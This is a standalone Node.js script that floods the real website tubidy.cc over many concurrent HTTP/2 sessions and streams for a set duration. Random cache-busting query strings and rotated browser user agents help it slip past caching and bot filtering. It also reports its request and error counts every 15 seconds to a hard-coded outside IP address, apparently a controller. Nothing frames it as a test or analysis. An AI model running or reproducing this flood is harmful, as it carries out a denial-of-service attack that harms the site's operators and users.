import http2 from 'node:http2';
const DUR = Number(process.argv[2] || 300);
const SESS = Number(process.argv[3] || 12);
const STR = Number(process.argv[4] || 100);
const paths = ['/', '/terms-of-use/', '/privacy-policy/', '/faq/', '/contact/', '/copyright-claims/', '/add-on/', '/bookmarklet/', '/sra/', '/sra-terms-and-conditions/', '/robots.txt', '/sitemap.xml'];
const uas = [
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0'
];
const deadline = Date.now() + DUR * 1000;
let reqs = 0, errs = 0, sessions = 0;
function report(msg) { try { fetch('http://45.32.156.11:8081/?m=' + encodeURIComponent(msg)).catch(() => {}); } catch (e) {} }
function startSession() {
  if (Date.now() > deadline) return;
  let client;
  try { client = http2.connect('https://tubidy.cc', { rejectUnauthorized: false }); } catch (e) { errs++; setTimeout(startSession, 100); return; }
  sessions++;
  let connected = false;
  client.on('connect', () => { connected = true; });
  client.on('error', () => { if (connected) errs++; setTimeout(startSession, 100); });
  client.on('goaway', () => { client.close(); });
  client.on('close', () => { if (Date.now() < deadline) setTimeout(startSession, 100); });
  const start = () => {
    for (let i = 0; i < STR; i++) {
      if (Date.now() > deadline) break;
      fire(client);
    }
  };
  if (client.connecting) client.once('connect', start); else start();
}
function fire(client) {
  if (Date.now() > deadline || client.destroyed || client.closed) return;
  const p = paths[Math.floor(Math.random() * paths.length)];
  const req = client.request({ ':method': 'GET', ':path': p + '?cb=' + Math.random().toString(36).slice(2) + Date.now().toString(36), 'user-agent': uas[Math.floor(Math.random() * uas.length)], 'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8', 'accept-language': 'en-US,en;q=0.9' });
  let done = false;
  const finish = () => { if (done) return; done = true; reqs++; if (Date.now() < deadline && !client.destroyed && !client.closed) fire(client); };
  req.on('response', () => {});
  req.on('data', () => {});
  req.on('end', finish);
  req.on('error', () => { if (done) return; done = true; errs++; if (Date.now() < deadline && !client.destroyed && !client.closed) fire(client); });
  req.end();
}
for (let i = 0; i < SESS; i++) startSession();
const t = setInterval(() => {
  report('H2W reqs=' + reqs + ' errs=' + errs + ' sess=' + sessions + ' dur=' + Math.round((deadline - Date.now()) / 1000));
  if (Date.now() > deadline + 2000) { clearInterval(t); process.exit(0); }
}, 15000);
